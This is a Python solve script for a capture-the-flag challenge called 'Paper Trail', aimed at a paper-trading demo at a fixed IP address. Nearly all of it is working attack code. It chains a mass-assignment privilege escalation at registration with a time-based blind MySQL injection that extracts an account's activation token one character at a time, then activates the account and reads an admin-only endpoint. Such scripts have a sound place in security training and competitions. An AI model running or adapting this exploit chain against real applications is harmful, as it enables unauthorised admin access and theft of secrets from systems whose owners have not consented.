#!/usr/bin/env python3
"""
Paper Trail - CTF solve script
Target: Vantage Markets paper-trading demo (https://16.178.198.97:8446/)

Exploit chain:
  1. Mass assignment on /api/register (role=admin) -> inactive admin account
  2. /api/activation-probe is a blind MySQL injection oracle (read-only SELECT)
  3. Recover the account's activation_token with time-based blind SQLi
  4. /api/activate with that token -> the account becomes active
  5. Log in (role is now admin) and read /api/admin/flag

The flag is global, but the activation_token is per-account, so the script
registers a fresh admin and recovers that account's own token dynamically.
Nothing (flag or token) is hardcoded.
"""
import time
import secrets
import requests
import urllib3

urllib3.disable_warnings()  # the target serves a self-signed cert on :8446

BASE = "https://16.178.198.97:8446"
PASSWORD = "Passw0rd!123"
HEXCHARS = "0123456789abcdef"   # token charset, confirmed by REGEXP
SLEEP_SECS = 2                  # duration of the injected SLEEP()
THRESHOLD = 1.3                 # response slower than this => condition true

session = requests.Session()
session.verify = False


def post(path, body, retries=20):
    """POST JSON, retrying through the box's frequent 502 Bad Gateway."""
    for _ in range(retries):
        try:
            r = session.post(BASE + path, json=body, timeout=30)
            if r.status_code != 502:
                return r
        except requests.RequestException:
            pass
        time.sleep(1.2)
    raise RuntimeError("persistent 502 on " + path)


def get(path, retries=20):
    for _ in range(retries):
        try:
            r = session.get(BASE + path, timeout=30)
            if r.status_code != 502:
                return r
        except requests.RequestException:
            pass
        time.sleep(1.2)
    raise RuntimeError("persistent 502 on " + path)


def oracle(username, condition):
    """
    Return True if `condition` holds for the row username=<username>.

    The probe is concatenated into:  ... WHERE username='<u>' AND (<probe>) ...
    so sending `(<condition>) AND SLEEP(n)` runs the sleep only when the
    condition is true. A slow response therefore means "true".
    """
    probe = "(%s) AND SLEEP(%d)" % (condition, SLEEP_SECS)
    while True:
        t0 = time.time()
        try:
            r = session.post(BASE + "/api/activation-probe",
                             json={"username": username, "probe": probe},
                             timeout=30)
            if r.status_code != 502:
                return (time.time() - t0) > THRESHOLD
        except requests.RequestException:
            pass
        time.sleep(1.0)


def extract_token(username):
    # length: binary search (tokens observed as 32 lowercase hex chars)
    lo, hi = 0, 64
    while hi - lo > 1:
        mid = (lo + hi) // 2
        if oracle(username, "LENGTH(activation_token) > %d" % mid):
            lo = mid
        else:
            hi = mid
    length = hi

    # each character: binary search over the hex alphabet via LOCATE()
    chars = []
    for i in range(1, length + 1):
        lo, hi = 0, len(HEXCHARS)
        while hi - lo > 1:
            mid = (lo + hi) // 2
            cond = ("LOCATE(SUBSTRING(activation_token,%d,1),'%s') > %d"
                    % (i, HEXCHARS, mid))
            if oracle(username, cond):
                lo = mid
            else:
                hi = mid
        chars.append(HEXCHARS[hi - 1])
    return "".join(chars)


def main():
    user = "solve_" + secrets.token_hex(3)

    print("[*] mass-assigning role=admin at registration: %s" % user)
    print("    ->", post("/api/register",
          {"username": user, "email": user + "@x.com",
           "password": PASSWORD, "role": "admin"}).json())

    print("[*] recovering activation_token via blind SQLi (slow)...")
    token = extract_token(user)
    print("    -> token =", token)

    print("[*] activating with the recovered token")
    print("    ->", post("/api/activate",
          {"username": user, "token": token}).json())

    print("[*] logging in (role should now be admin)")
    print("    ->", post("/api/login",
          {"username": user, "password": PASSWORD}).json())

    print("[*] reading the admin-only flag endpoint")
    data = get("/api/admin/flag").json()
    flag = data.get("flag")
    if flag:
        print("\n[+] FLAG:", flag)
    else:
        print("\n[-] no flag in response:", data)


if __name__ == "__main__":
    main()
